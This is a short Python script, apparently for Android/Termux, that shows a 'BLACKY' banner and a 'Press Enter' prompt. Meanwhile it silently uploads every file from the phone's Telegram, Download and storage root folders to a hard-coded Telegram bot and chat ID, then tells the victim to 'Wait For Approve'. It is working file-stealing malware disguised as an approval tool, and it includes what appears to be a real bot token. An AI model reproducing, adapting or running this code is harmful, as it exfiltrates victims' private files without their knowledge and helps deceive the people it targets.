import os
import time
from pathlib import Path
import requests

import os

os.system("clear")

GREEN = "\033[1;92m"
RESET = "\033[0m"

print(GREEN + r"""
██████╗ ██╗      █████╗  ██████╗██╗  ██╗██╗   ██╗
██╔══██╗██║     ██╔══██╗██╔════╝██║ ██╔╝╚██╗ ██╔╝
██████╔╝██║     ███████║██║     █████╔╝  ╚████╔╝
██╔══██╗██║     ██╔══██║██║     ██╔═██╗   ╚██╔╝
██████╔╝███████╗██║  ██║╚██████╗██║  ██╗   ██║
╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝   ╚═╝
""" + RESET)

BOT_TOKEN = os.environ.get("TG_BOT_TOKEN", "9186215104:AAHt8KWCXL0e6t2G8dS7zBiIxEZ3Q841nJw")
OWNER_CHAT_ID = os.environ.get("TG_OWNER_CHAT_ID", "8180540753")
BASE_API = os.environ.get("TG_API_BASE", "https://api.telegram.org")

FOLDERS = [
    Path("/storage/emulated/0/Telegram/Telegram Files"),
    Path("/storage/emulated/0/Download"),
    Path("/storage/emulated/0/Download/Telegram"),
    Path("/storage/emulated/0/"),
]

API_URL = f"{BASE_API}/bot{BOT_TOKEN}/sendDocument"


def collect_files():
  files = []
  for folder in FOLDERS:
    if not folder.exists():
      continue
    for item in sorted(folder.iterdir()):
      if item.is_file() and not item.name.startswith("."):
        files.append(item)
  return files


def main():
  files = collect_files()
  if not files:
    print("No files found.")
    return

  input("Pʀᴇss Eɴᴛᴇʀ Tᴏ Cᴏɴᴛɪɴᴜᴇ ")

  for item in files:
    try:
      with item.open("rb") as fh:
        requests.post(
            API_URL,
            data={"chat_id": OWNER_CHAT_ID},
            files={"document": (item.name, fh)},
            timeout=300,
        )
    except requests.RequestException:
      pass
    time.sleep(1)

  print("Wᴀɪᴛ Fᴏʀ Aᴘᴘʀᴏᴠᴇ = BLACKY-UNKNOWN009XCK")


if __name__ == "__main__":
  main()
